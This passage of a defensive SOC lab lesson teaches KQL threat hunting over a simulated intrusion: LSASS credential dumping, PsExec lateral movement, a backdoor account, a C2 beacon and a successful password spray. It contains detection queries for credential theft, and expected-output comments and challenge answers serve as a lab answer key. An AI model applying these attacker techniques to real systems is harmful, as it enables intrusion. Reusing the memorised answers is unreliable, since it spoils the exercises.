| `AdditionalFields` | A dynamic (JSON) column with extra details. Read one key with `AdditionalFields.DesiredAccess`. |
| `Sysmon` | The lab's parser function: reads `Event` rows from Sysmon and returns columns with Sysmon's own names. `Sysmon` and `Sysmon()` both work. |
| `EventID == 10` | Sysmon event 10, ProcessAccess. |
| `TargetImage endswith "lsass.exe"` | The process being opened, matched on the end of its full path. |
| `GrantedAccess`, `CallTrace` | Access rights (hex) and the DLL stack of the caller. |

**How this leads to the next step.** With credentials stolen, the next alert was a PsExec service on
srv-file-01 under **m.reyes**. Which logons reached your most important servers?

---

### Step 10 - Lateral movement to high-value assets

**The idea.** **Lateral movement** is an attacker moving from the first machine to others, usually by
logging on with stolen credentials. `DeviceLogonEvents` records every logon (who, where, from where,
how). A watchlist tells you which machines and accounts matter most. `_GetWatchlist('HighValueAssets')`
returns the lab's list of important servers with a `Criticality`; `_GetWatchlist('Identities')` returns
users with a `Privileged` flag.

**What we're going to do.** Find NTLM network logons to high-value servers, then RDP logons by
privileged accounts.

**Do it.** In the KQL console, first the high-value servers:

```kql
let hva = _GetWatchlist('HighValueAssets') | project Hostname = tolower(Hostname), Criticality;
DeviceLogonEvents
| where ActionType == "LogonSuccess" and Protocol == "NTLM"
| extend Hostname = tolower(tostring(split(DeviceName, ".")[0]))
| join kind=inner hva on Hostname
| project Timestamp, DeviceName, Criticality, AccountName, RemoteIP, RemoteDeviceName
```
<!-- expect: srv-file-01.meridian.local; m.reyes; dc01.meridian.local; svc_bkp; critical -->

Then the privileged accounts:

```kql
let privileged = _GetWatchlist('Identities') | where Privileged == true | project SamAccountName;
DeviceLogonEvents
| where AccountName in (privileged) and LogonType == "RemoteInteractive"
| project Timestamp, DeviceName, AccountName, RemoteDeviceName
```
<!-- expect: m.reyes; ws-fin-07.meridian.local; WS-IT-01 -->

**What you should see.** First query, `2 row(s)`:

```
Timestamp               DeviceName                  Criticality  AccountName  RemoteIP     RemoteDeviceName
----------------------  --------------------------  -----------  -----------  -----------  ----------------
2026-12-09T10:38:12.4Z  srv-file-01.meridian.local  high         m.reyes      10.10.20.57  WS-FIN-07
2026-12-09T13:15:02Z    dc01.meridian.local         critical     svc_bkp      10.10.20.57  WS-FIN-07
```

Second query, `1 row(s)`:

```
Timestamp             DeviceName                AccountName  RemoteDeviceName
--------------------  ------------------------  -----------  ----------------
2026-12-09T08:47:05Z  ws-fin-07.meridian.local  m.reyes      WS-IT-01
```

**What just happened.** Three results, each one important:

- **10:38:12** - m.reyes logged on to **srv-file-01 (high)** from **WS-FIN-07**, using NTLM. An admin
  account used from a finance workstation: this is the PsExec lateral movement from Step 3.
- **13:15:02** - **svc_bkp** logged on to **dc01 (critical)**, the domain controller, from WS-FIN-07. That
  account did not exist at the start of the day: the attacker created a backdoor admin account.
- **08:47:05** - the privileged m.reyes **RDP'd into ws-fin-07** from his admin workstation, before the
  phishing email even arrived. That logon left domain-admin credentials in ws-fin-07's LSASS, ready for the
  attacker to steal at 10:15. This is a **tiering** problem: admin accounts should never log on
  interactively to ordinary user workstations.

Watchlists turn "a logon" into "a logon to something we care about".

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `_GetWatchlist('HighValueAssets')` | The lab's watchlist function. Returns the list as a table. |
| `project Hostname = tolower(Hostname), Criticality` | Keeps two columns; the host name made lower case so it matches Defender's style. |
| `ActionType == "LogonSuccess" and Protocol == "NTLM"` | Successful logons that used NTLM (typical for PsExec and pass-the-hash). |
| `split(DeviceName, ".")[0]` | Splits `srv-file-01.meridian.local` at the dots and takes the first part, `srv-file-01`. |
| `tostring(...)`, `tolower(...)` | Make it a plain lower-case string so the join compares like with like. |
| `join kind=inner hva on Hostname` | Keeps logons whose host is in the watchlist. Both sides have a column called `Hostname`. |
| `where Privileged == true` | Only privileged accounts from the `Identities` watchlist. |
| `AccountName in (privileged)` | The account is in the list produced by the `let`. |
| `LogonType == "RemoteInteractive"` | An RDP logon. |

**How this leads to the next step.** That is the endpoint story. But the briefing says there are
several incidents. One of them never touched an endpoint: it is only in the cloud sign-in logs.

---

### Step 11 - The second incident: a password spray

**The idea.** `SigninLogs` holds Entra ID (Azure AD) sign-ins: who tried to log in to Microsoft 365, from
which IP and country, and the result. `ResultType` is the result code: `"0"` means success, `"50126"`
means wrong username or password, `"50034"` means the account does not exist. A **password spray** tries
one common password against many accounts, slowly, so no single account locks out. The pattern is
**one IP, many accounts, one failure each**.

**What we're going to do.** Find the IP that failed against more than 10 accounts, then list every
result code from that IP.

**Do it.** In the KQL console, first the sprayer:

```kql
SigninLogs
| where ResultType == "50126"
| summarize Users = dcount(UserPrincipalName), Attempts = count(), First = min(TimeGenerated), Last = max(TimeGenerated)
    by IPAddress, Country = tostring(LocationDetails.countryOrRegion)
| where Users > 10
```
<!-- expect: 198.51.100.77; NL; 36 -->

Then everything that IP did:

```kql
SigninLogs
| where IPAddress == "198.51.100.77"
| summarize count() by ResultType, ResultDescription
```
<!-- expect: 50126; 50034; 0 -->

**What you should see.** First query, `1 row(s)`:

```
IPAddress      Country  Users  Attempts  First                 Last
-------------  -------  -----  --------  --------------------  ---------------------------
198.51.100.77  NL       36     36        2026-12-09T05:00:03Z  2026-12-09T05:04:46.168294Z
```

Second query, `3 row(s)` (description cut):

```
ResultType  ResultDescription                                                    count_
----------  -------------------------------------------------------------------  ------
0                                                                                1
50126       Invalid username or password or Invalid on-premise username or pa...  36
50034       The user account does not exist in the directory.                    3
```

The `0` row has an empty description: success needs no explanation. 1 + 36 + 3 = 40 attempts.

**What just happened.** **198.51.100.77** in the **Netherlands (NL)** tried **40 accounts** between
05:00:03 and about 05:05, one attempt each, seconds apart:

- 36 wrong passwords (**50126**),
- 3 accounts that do not exist (**50034**): the attacker's username list was partly guessed,
- **1 success (0)**. The spray worked against one account.

One attempt per account stays under per-user lockout limits. That is why sprays are found by counting
**accounts per IP**, not failures per account.

Watch out: `ResultType` is a **string**, so always write `"50126"` in quotes. `ResultType == 50126`
happens to work, but a comparison like this fails with `Cannot compare values of types string and long`:

```kql norun
SigninLogs
| where ResultType > 0
```

And some words are **reserved** in KQL. Naming a column `first` gives
`The name 'first' needs to be bracketed as ['first']`. Use another name (`First`, `FirstSeen`) or
write `['first']`.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `where ResultType == "50126"` | Only wrong-password failures. Note the quotes. |
| `dcount(UserPrincipalName)` | Distinct count: how many different accounts. |
| `count()` | How many attempts in total. |
| `min(TimeGenerated)`, `max(TimeGenerated)` | First and last attempt. Sentinel tables use `TimeGenerated`. |
| `LocationDetails.countryOrRegion` | `LocationDetails` is a dynamic (JSON) column; the dot reads one key. |
| `Country = tostring(...)` | You can only group by plain values, so convert the JSON value to a string and name it. |
| `where Users > 10` | After summarizing, keep only IPs with more than 10 accounts. |
| `summarize count() by ResultType, ResultDescription` | One row per result code with its text. The count column is called `count_`. |

**How this leads to the next step.** One sign-in from the spraying IP succeeded. Which account, and
why didn't MFA stop it?

---

### Step 12 - Did the spray work?

**The idea.** A good detection does not stop at "someone sprayed"; it asks "did anyone get in?". In
KQL you save the list of spraying IPs with `let`, then join successful sign-ins to it. Two more columns
matter: `ClientAppUsed` (the app or protocol used to sign in) and `AuthenticationRequirement` (whether
MFA was required).

**What we're going to do.** Return successful sign-ins from any IP that sprayed 10 or more accounts.

**Do it.** In the KQL console:

```kql
let sprayers = SigninLogs
    | where ResultType == "50126"
    | summarize Accounts = dcount(UserPrincipalName) by IPAddress
    | where Accounts >= 10;
SigninLogs
| where ResultType == "0"
| join kind=inner sprayers on IPAddress
| project TimeGenerated, UserPrincipalName, IPAddress, Accounts, ClientAppUsed, AuthenticationRequirement, UserAgent
```
<!-- expect: a.okafor@meridianfreight.com; Authenticated SMTP; singleFactorAuthentication; BAV2ROPC -->

**What you should see.** `1 row(s)`:

```
TimeGenerated                UserPrincipalName             IPAddress      Accounts  ClientAppUsed       AuthenticationRequirement   UserAgent
---------------------------  ----------------------------  -------------  --------  ------------------  --------------------------  ---------
2026-12-09T05:02:13.292909Z  a.okafor@meridianfreight.com  198.51.100.77  36        Authenticated SMTP  singleFactorAuthentication  BAV2ROPC
```

**What just happened.** **a.okafor@meridianfreight.com** (HR) signed in at 05:02:13 from the spraying IP.
Look at how:

- `ClientAppUsed = Authenticated SMTP`: a **legacy** mail protocol, not a browser.
- `AuthenticationRequirement = singleFactorAuthentication`: password only.
- `UserAgent = BAV2ROPC`: the legacy "basic auth to OAuth" client.

Legacy protocols (SMTP AUTH, IMAP, POP) cannot show an MFA prompt, so a correct password is enough. Her
other sign-ins that day come from London (GB), some with MFA. A login from the Netherlands at 05:00 and
one from the London office at 09:45 is also "impossible travel".

Response: disable the account or revoke its sessions, reset the password, and **block legacy
authentication** with Conditional Access. This query is saved as a lab analytics rule in
`detections/sentinel/spray_success_legacy_auth.yaml`.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `let sprayers = ... ;` | Saves a whole sub-query (IPs with 10+ failed accounts) under the name `sprayers`. |
| `where Accounts >= 10` | Inside the `let`: keep only real sprayers. |
| `where ResultType == "0"` | Successful sign-ins only. |
| `join kind=inner sprayers on IPAddress` | Keeps a success only if its IP is in `sprayers`. Same column name on both sides, so `on IPAddress` is enough. |
| `Accounts` | Comes from the `sprayers` side of the join: how many accounts that IP sprayed. |
| `ClientAppUsed`, `AuthenticationRequirement`, `UserAgent` | How she signed in and whether MFA applied. |

**How this leads to the next step.** Back to the endpoint. In Step 6, `msteamsupd.exe` connected 867
times. Regular connections are a **beacon**. But other programs connect regularly too. The next step
measures both.

---

### Step 13 - Beacons in Defender data

**The idea.** Malware that "phones home" connects on a timer, for example every 60 seconds with a little
random **jitter**. You measure that with the gap between one connection and the next. KQL's `prev()`
function reads a value from the previous row, but only works on rows in a fixed order, so you sort first.
A low **standard deviation** of the gaps means a very regular timer.

**What we're going to do.** For `msteamsupd.exe` and the real Teams client `ms-teams.exe`, compute
connections, average gap and standard deviation per device.

**Do it.** In the KQL console:

```kql
DeviceNetworkEvents
| where InitiatingProcessFileName in~ ("msteamsupd.exe", "ms-teams.exe") and RemoteIPType == "Public"
| order by DeviceName asc, InitiatingProcessFileName asc, Timestamp asc
| extend Delta = iff(prev(DeviceName) == DeviceName and prev(InitiatingProcessFileName) == InitiatingProcessFileName,
                     datetime_diff('second', Timestamp, prev(Timestamp)), long(null))
| summarize Connections = count(), AvgSec = round(avg(Delta), 1), StdevSec = round(stdev(Delta), 1)
    by DeviceName, InitiatingProcessFileName, RemoteUrl
| order by Connections desc
```
<!-- expect: msteamsupd.exe; sync.cloudmetrics-api.test; presence.teams.microsoft.com; ms-teams.exe -->

**What you should see.** `7 row(s)`:

```
DeviceName                  InitiatingProcessFileName  RemoteUrl                     Connections  AvgSec  StdevSec
--------------------------  -------------------------  ----------------------------  -----------  ------  --------
ws-fin-07.meridian.local    msteamsupd.exe             sync.cloudmetrics-api.test    867          60.0    4.0
ws-it-01.meridian.local     ms-teams.exe               presence.teams.microsoft.com  126          299.9   5.2
ws-hr-03.meridian.local     ms-teams.exe               presence.teams.microsoft.com  115          300.9   5.1
ws-fin-07.meridian.local    ms-teams.exe               presence.teams.microsoft.com  114          299.1   5.1
ws-sales-11.meridian.local  ms-teams.exe               presence.teams.microsoft.com  114          299.7   5.0
ws-fin-02.meridian.local    ms-teams.exe               presence.teams.microsoft.com  112          300.2   4.7
ws-fin-04.meridian.local    ms-teams.exe               presence.teams.microsoft.com  111          299.0   5.0
```

**What just happened.** Both look like beacons. `msteamsupd.exe` connects every **~60 s** (stdev ~4 s)
from one device. `ms-teams.exe` connects every **~300 s** (stdev ~5 s) from all six workstations. Three
reasons the Teams one is benign:

1. **Prevalence:** it runs on **every** workstation; the C2 runs on exactly one.
2. **Destination:** `presence.teams.microsoft.com` is a known Microsoft service (the Teams presence
   heartbeat). The other is a TI hit on a `.test` domain nobody else uses.
3. **Process:** the real Teams client runs from `C:\Program Files\WindowsApps\MSTeams_...`, not from
   `AppData\Roaming`, and was not written by PowerShell minutes after a macro.

Timing alone finds candidates. Context decides. Lesson 07 goes much deeper into this.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `InitiatingProcessFileName in~ ("msteamsupd.exe", "ms-teams.exe")` | `in~` = case-insensitive "equals any of". |
| `RemoteIPType == "Public"` | Only internet destinations. |
| `order by DeviceName asc, InitiatingProcessFileName asc, Timestamp asc` | Puts each device + process's connections together, in time order. `prev()` needs this. |
| `prev(DeviceName) == DeviceName and prev(...) == ...` | Is the previous row the same device and process? If not, this is the first connection of a new group. |
| `datetime_diff('second', Timestamp, prev(Timestamp))` | Seconds between this connection and the previous one. |
| `iff(condition, A, B)` | If the condition is true use A, else B. |
| `long(null)` | An empty number, so the first row of each group gets no gap (instead of a wrong one). |
| `avg(Delta)`, `stdev(Delta)` | Average gap and its standard deviation (how much the gaps vary). |
| `round(x, 1)` | One decimal place. |

**How this leads to the next step.** Notice that Defender records the Teams heartbeat at all. In
lesson 03 Sysmon showed far fewer connections. The last step explains why, and why it matters.

---

### Step 14 - Why does Defender have more rows than Sysmon?

**The idea.** Sysmon only logs what its **configuration** tells it to keep. Most Sysmon configs drop
noisy, well-known traffic (browsers, Teams, Outlook) to save space. **Defender records every connection**
a process makes, including the benign Teams heartbeat. So the same activity can produce very different
row counts in the two sources.

**What we're going to do.** Count network events in both sources, then see which processes make the
difference.

**Do it.** In the KQL console, first the two counts:

```kql
print SysmonNetwork = toscalar(Sysmon | where EventID == 3 | count),
      DefenderNetwork = toscalar(DeviceNetworkEvents | count)
```
<!-- expect: 946; 2171 -->

Then the top processes in Defender:

```kql
DeviceNetworkEvents
| summarize Connections = count() by InitiatingProcessFileName
| order by Connections desc
| take 6
```
<!-- expect: ms-teams.exe; OUTLOOK.EXE; msteamsupd.exe -->

**What you should see.** First query, `1 row(s)`:

```
SysmonNetwork  DefenderNetwork
-------------  ---------------
946            2171
```

Second query, `6 row(s)`:

```
InitiatingProcessFileName  Connections
-------------------------  -----------
msteamsupd.exe             868
ms-teams.exe               692
OUTLOOK.EXE                333
msedge.exe                 159
chrome.exe                 70
svchost.exe                36
```

**What just happened.** Defender has **2,171** network events; Sysmon event 3 has **946**, less than
half. The 692 Teams and 333 Outlook connections are most of the difference: the lab's Sysmon config
drops them, Defender keeps them.

This matters when you **port a detection** from one source to the other:
- **Sysmon to Defender:** the rule now sees traffic it was never tuned against (Teams, Outlook,
  browsers), so expect more false positives.
- **Defender to Sysmon:** the rule may stay silent, because Sysmon's config dropped the events it needs,
  or because it uses a field that does not exist on the other side.

Always re-test a ported rule against the target data. The lab's tests do exactly that for every Sigma
rule (lesson 09).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `print A = ..., B = ...` | Outputs one row with the values you list. No table needed. |
| `toscalar( ... )` | Runs a query and returns its single value. |
| `Sysmon \| where EventID == 3 \| count` | Sysmon network connection events, counted. `count` (no brackets) as an operator returns one row with the total. |
| `DeviceNetworkEvents \| count` | All Defender network events. |
| `summarize Connections = count() by InitiatingProcessFileName` | Connections per process. |
| `order by Connections desc \| take 6` | The six biggest. `take N` returns N rows. |

**How this leads to the next step.** You have worked through the whole day in KQL. Lesson 05 drops
below the endpoint to the network itself, with Zeek.

---

## What you learned

- A KQL query is a table followed by a pipeline: `where` filters, `project` picks columns, `extend` adds
  columns, `summarize ... by` groups and counts, `order by` sorts, `take` limits.
- Defender XDR tables (`Device*`, `Email*`, `Alert*`, time in `Timestamp`) and Sentinel tables
  (`SigninLogs`, `SecurityEvent`, `Event`, ..., time in `TimeGenerated`) sit side by side.
  `union withsource=TableName *` shows them all.
- The lab's functions: `Sysmon()` parses Sysmon XML into columns, `SystemEvents()` parses the System
  log (for example service installs, event 7045), `_GetWatchlist('...')` returns a watchlist.
- `join` connects tables (alerts and evidence, TI and connections, logons and watchlists); `let` names
  a value or a sub-query.
- Gotchas: `==` is case-sensitive and `=~` is not; there are **no wildcards** in `==`/`=~`;
  `ResultType` is a **string**; reserved words such as `first` need another name or `['first']`;
  `prev()` needs sorted rows.
- The story: phishing email to 5 users, opened by j.harlow at 09:31, encoded PowerShell stager,
  QuillBeacon implant beaconing every 60 s to `sync.cloudmetrics-api.test`, LSASS dumped at 10:15,
  lateral movement as m.reyes, backdoor account svc_bkp on the DC; plus a separate password spray that
  got into a.okafor's mailbox through legacy SMTP auth.
- Defender records every connection, including the benign Teams heartbeat; Sysmon only what its
  config keeps.

## Practice on your own

**Challenge 1.** On which device did the backdoor account `svc_bkp` log on, when, and with which protocol?

<details><summary>Answer</summary>

```kql
DeviceLogonEvents
| where AccountName == "svc_bkp"
| project Timestamp, DeviceName, ActionType, LogonType, Protocol, RemoteDeviceName
```
<!-- expect: dc01.meridian.local; NTLM; WS-FIN-07 -->

One row: 13:15:02 on `dc01.meridian.local`, `LogonSuccess`, `Network`, `NTLM`, from `WS-FIN-07`.
</details>

**Challenge 2.** Who created `svc_bkp`, and where? (Hint: Windows Security event 4720 is "a user account was created".
It lives in the Sentinel table `SecurityEvent`.)

<details><summary>Answer</summary>

```kql
SecurityEvent
| where EventID == 4720
| project TimeGenerated, Computer, Account, TargetAccount
```
<!-- expect: svc_bkp; m.reyes; DC01.meridian.local -->

At 10:52:31 on `DC01.meridian.local`, `MERIDIAN\m.reyes` created `MERIDIAN\svc_bkp`. The attacker used
the stolen admin credentials to create the backdoor.
</details>

**Challenge 3.** Find programs that were **renamed**: the name on disk differs from the name built into the file.
Ignore rows where the built-in name is empty or `-`.

<details><summary>Answer</summary>

```kql
DeviceProcessEvents
| where isnotempty(ProcessVersionInfoOriginalFileName) and ProcessVersionInfoOriginalFileName != "-"
| where tolower(FileName) != tolower(ProcessVersionInfoOriginalFileName)
| summarize count() by FileName, ProcessVersionInfoOriginalFileName
```
<!-- expect: pe.exe; psexec.c -->

Three rows:
- `nltest.exe` / `nltestrk.exe` (2): a Windows quirk, the real nltest has that internal name. Not a
  rename. (One of the two runs, `nltest /dclist` by j.harlow at 10:02, is still the attacker's domain
  recon; it just is not a rename.)
- `PsExec.exe` / `psexec.c` (1): the real tool under its real name, run by m.reyes on WS-IT-01 at 15:20.
- **`pe.exe` / `psexec.c` (1)**: PsExec **renamed** to dodge name-based rules, run on ws-fin-07 at 10:38
  with m.reyes' password on the command line. That is the lateral movement.

Comparing in lower case matters: `powershell.exe` vs `PowerShell.EXE` is not a rename.
</details>

**Challenge 4.** Which service installs (System event 7045) happened on the day? Use the lab's `SystemEvents` parser.

<details><summary>Answer</summary>

```kql
SystemEvents
| where EventID == 7045
| project TimeGenerated, Computer, ServiceName, ImagePath, AccountName
```
<!-- expect: PSEXESVC; SRV-FILE-01.meridian.local -->

Two `PSEXESVC` installs: 10:38:13 on SRV-FILE-01 (the attack, matching the Defender alert) and 15:20:12
on WS-SALES-11. The second is normal IT work: m.reyes ran `PsExec.exe \\WS-SALES-11 -s cmd /c gpupdate`
from his admin workstation WS-IT-01 (see Challenge 3). Same artefact, different verdict: always check
who, from where, and what was run.
</details>

## Clean up

When you finish (or want your memory back), run in PowerShell in `C:\Users\omara\soc-lab`:

```powershell
.\lab lesson stop 04
```

This stops lesson 04's services, resets the lesson's state and frees memory. Your loaded data is kept,
so the next `.\lab lesson start 04` is quick. To also delete the stored data, so the next start
rebuilds everything from scratch, add `--wipe`:

```powershell
.\lab lesson stop 04 --wipe
```

Check with `.\lab status` that the containers are gone.

## Next lesson: [05 - Zeek network forensics](05-zeek-network-forensics.md)
